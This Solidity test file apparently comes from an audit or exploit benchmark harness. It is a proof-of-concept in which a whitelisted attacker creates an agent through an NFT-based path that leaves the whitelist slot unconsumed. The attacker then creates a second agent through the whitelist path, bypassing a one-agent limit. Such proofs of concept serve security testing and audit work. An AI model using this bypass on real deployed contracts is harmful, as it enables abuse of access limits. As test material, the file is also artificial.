// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L08_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;
    uint256 internal constant TOKEN_ID_1 = 1;
    uint256 internal constant TOKEN_ID_2 = 2;

    function _setup() private {
        attacker = address(0xA11CE);
        nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, TOKEN_ID_1);
        nft.mint(attacker, TOKEN_ID_2);

        // Owner reset: whitelist status becomes Issued and tokenId1 becomes Init.
        blueprint.resetAgentCreationStatus(attacker, TOKEN_ID_1);
    }

    function _firstNftAgent() private returns (bytes32 reqId) {
        vm.prank(attacker);
        reqId = blueprint.createAgentWithNFT(
            bytes32(uint256(1)),
            "base64Proposal1",
            address(0),
            "https://server1",
            TOKEN_ID_1
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();

        bytes32 firstReq = _firstNftAgent();
        assertTrue(firstReq != bytes32(0), "first agent not created");

        // NFT path must not consume the whitelist slot.
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed by NFT path");

        vm.prank(attacker);
        bool ok = _bypass(
            "whitelistedUserCreatesSecondAgentAfterNFTPath",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
                bytes32(uint256(2)),
                "base64Proposal2",
                address(0),
                "https://server2",
                TOKEN_ID_2
            )
        );
        assertTrue(ok, "bypass failed");

        bytes32 secondReq = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(secondReq != bytes32(0), "second agent not created");
        assertTrue(secondReq != firstReq, "second request same as first");
    }
}
